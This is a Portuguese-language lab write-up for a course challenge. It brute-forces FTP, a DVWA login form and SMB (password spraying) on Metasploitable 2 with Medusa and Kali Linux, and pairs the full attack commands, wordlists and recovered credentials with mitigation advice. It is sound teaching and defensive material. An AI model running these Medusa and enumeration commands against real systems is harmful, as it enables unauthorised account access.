# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático de auditoria de segurança em ambiente controlado, desenvolvido para o desafio
**"Criando um Ataque Brute Force de senhas com Medusa e Kali Linux"** da [DIO](https://www.dio.me).

Simulei ataques de força bruta contra três serviços distintos — **FTP**, **formulário web (DVWA)** e
**SMB (password spraying)** — usando o **Medusa** no **Kali Linux**, validei os acessos obtidos e propus
**medidas de mitigação** para cada cenário. Todos os prints deste repositório são da execução real do
laboratório, feita em 08/12/2026.

---

## Aviso legal e ético

> Todas as atividades deste repositório foram executadas em um **laboratório isolado**, composto por
> máquinas virtuais **propositalmente vulneráveis** (Metasploitable 2 e DVWA), em uma **rede interna
> host-only sem acesso à internet**, e **em sistemas de minha propriedade**.
>
> Força bruta, enumeração e password spraying contra sistemas de terceiros **sem autorização formal e por
> escrito** são crimes (no Brasil, enquadráveis no Art. 154-A do Código Penal — invasão de dispositivo
> informático). O conteúdo aqui tem finalidade **exclusivamente educacional e defensiva**: entender como o
> ataque funciona para saber como **se proteger**.

---

## Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de senhas em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o GitHub como portfólio técnico.

---

## Ambiente utilizado

| Componente | Versão |
|------------|--------|
| Hipervisor | Oracle VirtualBox 7.2 (host Windows 11) |
| Atacante | Kali Linux 2026.3 (VM oficial para VirtualBox) |
| Alvo | Metasploitable 2 (Linux 2.6, 32-bit) |
| Aplicação web | DVWA (embutido no Metasploitable 2) |
| Ferramentas | Medusa v2.3, Nmap 7.99, enum4linux, curl |

---

## O que é o Medusa?

O **Medusa** é um *brute-forcer* de login paralelo, modular e rápido. Em vez de testar senhas manualmente,
ele automatiza tentativas contra um serviço de autenticação, testando combinações de usuários e senhas a
partir de listas (*wordlists*).

| Parâmetro | Função |
|-----------|--------|
| `-h` | Host/IP do alvo |
| `-u` / `-U` | Um usuário / uma wordlist de usuários |
| `-p` / `-P` | Uma senha / uma wordlist de senhas |
| `-M` | Módulo do serviço (`ftp`, `web-form`, `smbnt`...) |
| `-m` | Parâmetro específico do módulo |
| `-t` | Número de logins paralelos (threads) |
| `-f` | Para no primeiro login válido encontrado |

---

## Arquitetura do laboratório

```
        +---------------------------------------------+
        |   Rede Host-Only (VirtualBox Host-Only      |
        |   Ethernet Adapter) - 192.168.56.0/24       |
        |   DHCP habilitado, sem rota para internet   |
        |                                             |
   +----+-------------+              +----------------+-----+
   |   KALI LINUX     |              |   METASPLOITABLE 2    |
   |   (Atacante)     |  ------->    |   (Alvo vulneravel)   |
   |  192.168.56.x    |   Medusa     |   192.168.56.101      |
   |  (via DHCP)      |              |   FTP . HTTP . SMB    |
   +------------------+              +-----------------------+
```

A rede **host-only** cria um segmento privado visível apenas entre as VMs e o host, **sem rota para a
internet nem para a rede local**. Assim, os ataques ficam **contidos no laboratório**.

---

## Passo 1 — Configuração do ambiente

1. Rede host-only no VirtualBox (`Arquivo -> Ferramentas -> Rede`): faixa `192.168.56.1/24`, DHCP habilitado.
2. Kali importado a partir do arquivo `.vbox` oficial; Metasploitable 2 criado como VM Linux 2.6 (32-bit)
   usando o disco `Metasploitable.vmdk`.
3. Nas duas VMs, **Adaptador 1** em **Placa de rede exclusiva de hospedeiro (host-only)** e demais
   adaptadores desabilitados.

![Rede host-only configurada](images/01-rede-hostonly.png)

No Metasploitable (login `msfadmin` / `msfadmin`), o IP do alvo:

```bash
ifconfig eth0
# inet addr:192.168.56.101  Bcast:192.168.56.255  Mask:255.255.255.0
```

![IP do alvo](images/01b-ip-alvo.png)

---

## Passo 2 — Reconhecimento com Nmap

```bash
nmap -sV -p 21,80,139,445 192.168.56.101
```

Resultado obtido:

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

![Nmap](images/02-nmap.png)

---

## Wordlists

Criadas no Kali, em `~/lab` (as mesmas estão na pasta [`wordlists/`](wordlists/)):

```bash
mkdir -p ~/lab && cd ~/lab
printf "msfadmin\nuser\nadmin\nroot\nservice\npostgres\nsys\nklog\nftp\nguest\n" > users.txt
printf "123456\npassword\nadmin\nroot\ntoor\nqwerty\nuser\nservice\npostgres\nmsfadmin\n" > passwords.txt
```

---

## Cenário 1 — Força bruta em FTP

O FTP (porta 21) transmite credenciais **em texto puro** e, no Metasploitable, aceita tentativas
ilimitadas de login.

```bash
medusa -h 192.168.56.101 -u msfadmin -P passwords.txt -M ftp -t 4 -f
```

Resultado: na 9ª senha da lista, o Medusa encontrou a credencial válida.

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Medusa no FTP](images/03-ftp-medusa.png)

> **Observação:** mesmo com `-f`, o Medusa ainda testou mais uma senha (`postgres`) depois do acerto.
> Isso acontece porque, com `-t 4`, as tentativas que já estavam em andamento nas outras threads terminam
> antes de ele parar.

**Validação do acesso:**

```bash
ftp 192.168.56.101
# 220 (vsFTPd 2.3.4)
# Name: msfadmin / Password: msfadmin
# 230 Login successful.
```

![Login FTP validado](images/04-ftp-login.png)

### Mitigação (FTP)
- Substituir FTP por **SFTP/FTPS** (transporte criptografado);
- **Bloqueio por tentativas** com `fail2ban`;
- Senhas fortes e diferentes do nome de usuário;
- Restringir o acesso por **IP/firewall**;
- Atualizar o serviço: o **vsftpd 2.3.4** é uma versão conhecida por ter tido um backdoor.

---

## Cenário 2 — Força bruta em formulário web (DVWA)

O módulo **Brute Force** do DVWA (`http://192.168.56.101/dvwa/vulnerabilities/brute/`) só pode ser
acessado por um usuário logado e, no nível **low**, não tem nenhuma proteção contra automação.

![DVWA - página Brute Force](images/05-dvwa-config.png)

**1. Obter uma sessão autenticada pelo terminal** (o Medusa precisa do cookie `PHPSESSID`):

```bash
curl -s -c cookie.txt -d "username=admin&password=password&Login=Login" \
  http://192.168.56.101/dvwa/login.php -o /dev/null
SESS=$(grep PHPSESSID cookie.txt | awk '{print $7}'); echo $SESS
```

**2. Ataque com o módulo `web-form`:**

```bash
medusa -h 192.168.56.101 -u admin -P passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"incorrect" \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=$SESS; security=low" -t 2 -f
```

| Parâmetro | Para que serve |
|-----------|----------------|
| `FORM` | Caminho do formulário atacado |
| `FORM-DATA` | Método (`get`) e nomes dos campos; o Medusa preenche usuário e senha |
| `DENY-SIGNAL` | Texto que aparece quando o login falha ("Username and/or password incorrect") |
| `CUSTOM-HEADER` | Envia o cookie da sessão logada e o nível de segurança |

Resultado:

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

![Medusa no DVWA](images/06-dvwa-medusa.png)

> **Verificação de falso positivo:** logo depois do acerto, o Medusa testou `123456` e **não** marcou
> sucesso, o que confirma que o `DENY-SIGNAL` estava distinguindo corretamente senha errada de certa.

### Mitigação (Web)
- **Rate limiting** e bloqueio progressivo por IP/conta;
- **CAPTCHA** após algumas tentativas falhas;
- **Bloqueio temporário de conta** (account lockout);
- **MFA/2FA** no login;
- Token **anti-CSRF** no formulário (dificulta automação simples);
- **WAF** e monitoramento de tentativas anômalas.

---

## Cenário 3 — Password spraying em SMB com enumeração de usuários

No **password spraying**, em vez de muitas senhas contra um usuário (o que dispararia bloqueios), testa-se
**uma senha comum contra muitos usuários**.

### 3.1 Enumeração de usuários

```bash
enum4linux -U 192.168.56.101 | grep "user:"
```

O Samba revelou **mais de 30 usuários** sem exigir senha (sessão nula), entre eles `msfadmin`, `user`,
`postgres`, `root`, `sys`, `klog` e `service`.

![Enumeração SMB](images/07-smb-enum.png)

### 3.2 Spraying com Medusa (módulo `smbnt`)

```bash
medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt -t 1
```

`-t 1` mantém uma tentativa por vez, como num spraying real, para gerar menos ruído.

Resultado:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A senha `msfadmin` só funcionou para o usuário `msfadmin` — e com acesso ao compartilhamento
administrativo **ADMIN$**. Os outros 9 usuários da lista falharam.

![Password spraying SMB](images/08-smb-spray.png)

### Mitigação (SMB / contas)
- **Bloquear sessões nulas** (`restrict anonymous`) para impedir a enumeração de usuários;
- **Política de senhas fortes**, proibindo senha igual ao nome de usuário;
- **Account lockout** bem calibrado;
- **Monitorar falhas de logon** entre muitas contas em curto intervalo (assinatura do spraying);
- Desativar **SMBv1** e manter o Samba atualizado;
- Restringir o acesso a compartilhamentos administrativos como `ADMIN$`.

---

## Resumo dos resultados

| Serviço | Alvo | Credencial encontrada | Validação | Evidência |
|---------|------|-----------------------|-----------|-----------|
| FTP | 192.168.56.101:21 | msfadmin / msfadmin | `230 Login successful` | `03`, `04` |
| Web (DVWA) | 192.168.56.101/dvwa | admin / password | `ACCOUNT FOUND` + falso positivo descartado | `05`, `06` |
| SMB | 192.168.56.101:445 | msfadmin / msfadmin | `ADMIN$ - Access Allowed` | `07`, `08` |

---

## Aprendizados

- **Senha igual ao usuário** foi o ponto fraco no FTP e no SMB. Uma wordlist de apenas 10 senhas bastou.
- **Ataque web exige contexto:** sem o cookie da sessão logada, o formulário do DVWA nem é alcançado.
- **Enumeração vem antes do ataque:** o Samba entregou a lista de usuários de graça, o que transforma o
  password spraying em algo muito mais eficiente.
- **Threads e `-f`:** com várias threads, o Medusa pode fazer algumas tentativas além do acerto.
- **Isolamento é obrigatório:** o Metasploitable nunca deve ficar exposto à internet ou à rede local.

---

## Mitigações gerais

1. **Senhas fortes e únicas**, nunca iguais ao nome de usuário;
2. **MFA/2FA** sempre que possível;
3. **Lockout + rate limiting** contra automação;
4. **Monitoramento e alertas** de tentativas de login falhas;
5. **Criptografia no transporte** (SFTP, HTTPS, SMB assinado);
6. **Menor privilégio** e remoção de contas/serviços ociosos;
7. **Atualizações**: o Metasploitable é propositalmente desatualizado; em produção, tudo deve estar em dia.

---

## Estrutura do repositório

```
medusa-bruteforce-lab/
├── README.md
├── wordlists/
│   ├── users.txt            # usuários usados nos cenários FTP e SMB
│   ├── passwords.txt        # senhas usadas nos cenários FTP e DVWA
│   └── spray-passwords.txt  # extensão opcional: poucas senhas comuns para spraying
├── scripts/
│   └── lab.sh               # todos os comandos do laboratório, comentados
└── images/                  # prints da execução real
```

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)

---

## Autor

**Prof. Álvaro Machado Júnior** — Professor de Informática e Segurança da Informação.
Desafio desenvolvido na formação da **DIO**.
